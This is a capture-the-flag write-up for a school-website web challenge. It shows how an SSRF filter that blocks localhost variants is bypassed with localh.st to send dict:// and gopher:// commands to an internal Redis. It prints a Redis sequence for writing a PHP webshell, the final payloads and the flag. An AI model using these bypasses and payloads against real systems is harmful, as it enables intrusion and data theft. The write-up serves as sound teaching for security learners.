# WannaGame Freshman 2026 - TIU

### Category: Web

### Description:
>Author: Winky

>I just built a website for my school. Can you check it?

## Solution

When we look into `app.py`, we can see a list of blocked alternatives to localhost 

>BLOCKED = ("localhost", "0.0.0.0", "::1", "127.", "0177.", "0x7f", "::ffff:", "0:0:0:0:0:0:0:1", "2130706433", "017700000001")

This is a sign of SSRF. After looking into some SSRF vulnerabilities, I found that `Redis` could potentially be the service allowing us to exploit the SSRF vulnerability (which the file `app.py` also mentioned the usage of `Redis`)
>REDIS_URL = os.environ.get("REDIS_URL", "redis://127.0.0.1:6379")


![dashboard](./images/2.png)
[Redis_SSRF](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Request%20Forgery/SSRF-Advanced-Exploitation.md#redis)
In order to exploit the SSRF vulnerability, we need an endpoint to submit the localhost, which is at `/image?url=https://` when we search in the HTML source

![source](./images/1.png)

We first have to find a URL that points to `localhost` but not in the `BLOCKED` list.

After searching, I see that `localh.st` worked fine (because mine was built by Docker so a successful alternative to localhost would show the challenge)

![localhost](./images/3.png)

While searching for ways to execute code, I came across `redis-cli` to run `Redis` commands

![redis-cli](./images/4.png)

In order to minimize the Redis payloads in [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Request%20Forgery/SSRF-Advanced-Exploitation.md#redis) that i had to try, in `app.py` we see `Redis` uses port `6379` so we just need to search for payloads with port `6379`

>REDIS_URL = os.environ.get("REDIS_URL", "redis://127.0.0.1:6379")

In the shell tab of Docker container, I ran the command `info` to make sure i was on the right track and compare it with the payloads and found that `gopher` and `dict` is able to get shell of redis-cli

![docker](./images/5.png)

![gopher](./images/6.png)

![dict](./images/7.png)

If we try the payloads in PayloadsAllTheThings, for example:

>dict://localh.st:6379/CONFIG%20SET%20dir%20/var/www/html

We would get:

>{"error":"curl failed"}

Because we're sending this payload through a URL, then to the SSRF URL so we need double HTTP encoding. Which means instead of %20 for whitespace, we need %2520 -> %20 (%25 is `%`) -> whitespace for the commands

I was heading for creating a new PHP file to do RCE on it (it is the main method that appeared in PayloadsAllTheThings)

Because Redis is a database system that stores everything in RAM, we can change the document root directory and rename the dump file to `file.php`. Then create a Redis key to achieve RCE through HTTP GET parameter. Then `SAVE` to force Redis to write the current in-memory database to disk.

>CONFIG SET dir /var/www/html
>
>CONFIG SET dbfilename file.php
>
>SET mykey "<?php system($_GET[0])?>"
>
>SAVE

My original aim was to read `init.py` so that we can read the flag in the code:

>FLAG = os.environ.get("FLAG", "W1{fake_flag}")

But it quickly failed due to `dir` and `dbfilename` both being `protected config` so we can't overwrite it so we have to find a different way. 


![dir](./images/8.png)

![db](./images/9.png)

When we look back inside `init.py`, we can see how the flag was put inside `flags`, by using Redis' `hset` command

>def main():
>
>    client = redis.Redis.from_url(REDIS_URL, decode_responses=True)
>
>
>    if not client.exists("posts"):
>
>        client.set("posts", json.dumps(POSTS, ensure_ascii=False))
>
>
>    if not client.exists("flags"):
>
>        client.hset("flags", secrets.token_hex(8), FLAG)

We read the values put inside `flags` using `HGETALL`

![hgetall](./images/10.png)

And those are the final steps of the challenge to get the flag

![p1](./images/11.png)

![p2](./images/12.png)

Additionally, if this were a black-box challenge, we could use `KEYS *` to list all the keys created in Redis 

![keys](./images/13.png)

### Final payload

/image?url=dict://localh.st:6379/hgetall%2520flags

/image?url=gopher://localh.st:6379/_hgetall%2520flags

### Flag
W1{n1c3_7rY_d1ddy}